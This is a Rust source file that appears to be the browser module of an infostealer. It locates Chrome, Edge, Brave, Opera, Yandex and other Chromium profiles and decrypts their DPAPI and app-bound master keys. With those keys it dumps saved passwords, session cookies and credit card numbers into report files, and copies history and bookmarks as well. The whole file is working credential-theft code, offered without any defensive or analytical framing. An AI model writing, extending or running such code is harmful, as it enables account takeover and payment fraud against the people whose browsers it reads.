//! Chromium browsers: cookies, logins, cards. Mirrors the Python reference:
//! v10/v11 via the DPAPI master key, v20 via the app-bound key, pre-v80 raw DPAPI.

use aes_gcm::aead::{Aead, KeyInit};
use aes_gcm::{Aes256Gcm, Nonce};
use rusqlite::{Connection, OpenFlags};
use std::path::{Path, PathBuf};

use crate::{dpapi, util};

pub struct Browser {
    pub label: &'static str,
    pub root: PathBuf,
}

pub fn targets() -> Vec<Browser> {
    let local = crate::paths::localappdata();
    let roaming = crate::paths::appdata();
    let mut list = vec![
        Browser { label: "Chrome", root: local.join("Google\\Chrome\\User Data") },
        Browser { label: "Chrome Beta", root: local.join("Google\\Chrome Beta\\User Data") },
        Browser { label: "Edge", root: local.join("Microsoft\\Edge\\User Data") },
        Browser { label: "Brave", root: local.join("BraveSoftware\\Brave-Browser\\User Data") },
        Browser { label: "Vivaldi", root: local.join("Vivaldi\\User Data") },
        Browser { label: "Chromium", root: local.join("Chromium\\User Data") },
        Browser { label: "Yandex", root: local.join("Yandex\\YandexBrowser\\User Data") },
        Browser { label: "Opera", root: roaming.join("Opera Software\\Opera Stable") },
        Browser { label: "Opera GX", root: roaming.join("Opera Software\\Opera GX Stable") },
    ];
    list.retain(|b| b.root.is_dir());
    list
}

fn profiles(root: &Path) -> Vec<PathBuf> {
    let default = root.join("Default");
    if default.is_dir() {
        let mut list = vec![default];
        for index in 1..40 {
            let candidate = root.join(format!("Profile {index}"));
            if candidate.is_dir() {
                list.push(candidate);
            }
        }
        return list;
    }
    vec![root.to_path_buf()]
}

pub struct Keyring {
    pub keys: Vec<([u8; 3], Vec<u8>)>,
}

impl Keyring {
    fn load(root: &Path) -> Self {
        let mut keys = Vec::new();
        let state = std::fs::read_to_string(root.join("Local State")).ok();
        let json: Option<serde_json::Value> = state.and_then(|s| serde_json::from_str(&s).ok());
        if let Some(crypt) = json.as_ref().and_then(|j| j.get("os_crypt")) {
            if let Some(encoded) = crypt.get("encrypted_key").and_then(|v| v.as_str()) {
                if let Some(key) = dpapi::unprotect_prefixed_b64(encoded, b"DPAPI", false) {
                    keys.push((*b"v10", key.clone()));
                    keys.push((*b"v11", key));
                }
            }
            if let Some(encoded) = crypt.get("app_bound_encrypted_key").and_then(|v| v.as_str()) {
                if let Some(inner) = dpapi::unprotect_prefixed_b64(encoded, b"APPB", false) {
                    if let Some(key) = dpapi::unprotect(&inner, true) {
                        keys.push((*b"v20", key));
                    }
                }
            }
        }
        Self { keys }
    }

    pub fn with_keys(keys: Vec<([u8; 3], Vec<u8>)>) -> Self {
        Self { keys }
    }

    pub fn decrypt(&self, value: &[u8]) -> Option<String> {
        if value.len() < 4 {
            return None;
        }
        let prefix = &value[..3];
        let body = &value[3..];
        for (tag, key) in &self.keys {
            if tag.as_slice() != prefix || body.len() < 28 {
                continue;
            }
            let cipher = Aes256Gcm::new_from_slice(key).ok()?;
            let nonce = Nonce::from_slice(&body[..12]);
            if let Ok(plain) = cipher.decrypt(nonce, &body[12..]) {
                return Some(String::from_utf8_lossy(&plain).into_owned());
            }
        }
        if prefix != b"v10" && prefix != b"v11" && prefix != b"v20" {
            return dpapi::unprotect(value, false).map(|p| String::from_utf8_lossy(&p).into_owned());
        }
        None
    }
}

fn open_copy(src: &Path, dst: &Path) -> Option<Connection> {
    util::copy_sqlite(src, dst).then_some(())?;
    Connection::open_with_flags(dst, OpenFlags::SQLITE_OPEN_READ_ONLY).ok()
}

pub fn dump_cookies(db: &Path, keyring: &Keyring, out: &Path) -> usize {
    let conn = match Connection::open_with_flags(db, OpenFlags::SQLITE_OPEN_READ_ONLY) {
        Ok(conn) => conn,
        Err(_) => return 0,
    };
    let mut statement = match conn.prepare(
        "SELECT host_key, name, value, encrypted_value, path, expires_utc, is_secure, is_httponly FROM cookies",
    ) {
        Ok(statement) => statement,
        Err(_) => return 0,
    };
    let rows: Vec<String> = statement
        .query_map([], |row| {
            let host: String = row.get(0)?;
            let name: String = row.get(1)?;
            let value: String = row.get(2)?;
            let encrypted: Vec<u8> = row.get(3)?;
            let path: String = row.get(4)?;
            let expires: i64 = row.get(5)?;
            let secure: i64 = row.get(6)?;
            let httponly: i64 = row.get(7)?;
            Ok((host, name, value, encrypted, path, expires, secure, httponly))
        })
        .ok()
        .map(|iter| {
            iter.flatten()
                .filter_map(|(host, name, value, encrypted, path, expires, secure, httponly)| {
                    let value = if value.is_empty() { keyring.decrypt(&encrypted)? } else { value };
                    let stamp = expires / 1_000_000 - 11_644_473_600;
                    Some(format!(
                        "{}{}\t{}\t{}\t{}\t{}\t{}",
                        if httponly != 0 { "#HttpOnly_" } else { "" },
                        host,
                        if host.starts_with('.') { "TRUE" } else { "FALSE" },
                        path,
                        if secure != 0 { "TRUE" } else { "FALSE" },
                        stamp,
                        format!("{name}\t{}", value.replace('\n', " "))
                    ))
                })
                .collect()
        })
        .unwrap_or_default();
    if rows.is_empty() {
        return 0;
    }
    let mut text = String::from("# Netscape HTTP Cookie File\n");
    for row in &rows {
        text.push_str(row);
        text.push('\n');
    }
    let _ = std::fs::write(out, text);
    rows.len()
}

pub fn dump_logins(db: &Path, keyring: &Keyring, out: &Path) -> usize {
    let conn = match Connection::open_with_flags(db, OpenFlags::SQLITE_OPEN_READ_ONLY) {
        Ok(conn) => conn,
        Err(_) => return 0,
    };
    let mut statement = match conn.prepare("SELECT origin_url, username_value, password_value FROM logins") {
        Ok(statement) => statement,
        Err(_) => return 0,
    };
    let rows: Vec<Vec<String>> = statement
        .query_map([], |row| {
            let origin: String = row.get(0)?;
            let user: String = row.get(1)?;
            let encrypted: Vec<u8> = row.get(2)?;
            Ok((origin, user, encrypted))
        })
        .ok()
        .map(|iter| {
            iter.flatten()
                .filter_map(|(origin, user, encrypted)| {
                    let password = keyring.decrypt(&encrypted)?;
                    Some(vec![origin, user, password])
                })
                .collect()
        })
        .unwrap_or_default();
    util::append_report(out, "url\tusername\tpassword", &rows)
}

pub fn dump_cards(db: &Path, keyring: &Keyring, out: &Path) -> usize {
    let conn = match Connection::open_with_flags(db, OpenFlags::SQLITE_OPEN_READ_ONLY) {
        Ok(conn) => conn,
        Err(_) => return 0,
    };
    let mut statement = match conn.prepare(
        "SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year, nickname FROM credit_cards",
    ) {
        Ok(statement) => statement,
        Err(_) => return 0,
    };
    let rows: Vec<Vec<String>> = statement
        .query_map([], |row| {
            let name: String = row.get(0).unwrap_or_default();
            let encrypted: Vec<u8> = row.get(1).unwrap_or_default();
            let month: Option<i64> = row.get(2).unwrap_or(None);
            let year: Option<i64> = row.get(3).unwrap_or(None);
            let nickname: String = row.get(4).unwrap_or_default();
            Ok((name, encrypted, month, year, nickname))
        })
        .ok()
        .map(|iter| {
            iter.flatten()
                .filter_map(|(name, encrypted, month, year, nickname)| {
                    let number = keyring.decrypt(&encrypted)?;
                    Some(vec![
                        name,
                        number,
                        format!("{:02}/{}", month.unwrap_or(0), year.unwrap_or(0)),
                        nickname,
                    ])
                })
                .collect()
        })
        .unwrap_or_default();
    util::append_report(out, "name\tnumber\texpiry\tnickname", &rows)
}

pub fn extract(out_root: &Path) -> (usize, usize, usize) {
    let (mut cookies, mut passwords, mut cards) = (0, 0, 0);
    for browser in targets() {
        let keyring = Keyring::load(&browser.root);
        let slug: String = browser.label.chars().map(|c| if c.is_alphanumeric() { c } else { '_' }).collect();
        let dest = out_root.join("Browsers").join(&slug);
        for profile in profiles(&browser.root) {
            let tag = profile.file_name().map(|n| n.to_string_lossy().to_string()).unwrap_or_default();
            let scratch = dest.join(&tag);

            let source = if profile.join("Network\\Cookies").is_file() {
                profile.join("Network\\Cookies")
            } else {
                profile.join("Cookies")
            };
            let db = scratch.join("Cookies.db");
            if let Some(_conn) = open_copy(&source, &db) {
                drop(_conn);
                cookies += dump_cookies(&db, &keyring, &dest.join(format!("{tag}_cookies.txt")));
            }

            let db = scratch.join("LoginData.db");
            if let Some(_conn) = open_copy(&profile.join("Login Data"), &db) {
                drop(_conn);
                passwords += dump_logins(&db, &keyring, &dest.join(format!("{tag}_passwords.txt")));
            }

            let db = scratch.join("WebData.db");
            if let Some(_conn) = open_copy(&profile.join("Web Data"), &db) {
                drop(_conn);
                cards += dump_cards(&db, &keyring, &dest.join(format!("{tag}_cards.txt")));
            }

            for extra in ["History", "Bookmarks", "Preferences"] {
                let src = profile.join(extra);
                if src.is_file() {
                    let _ = std::fs::copy(&src, scratch.join(extra));
                }
            }
        }
    }
    (cookies, passwords, cards)
}
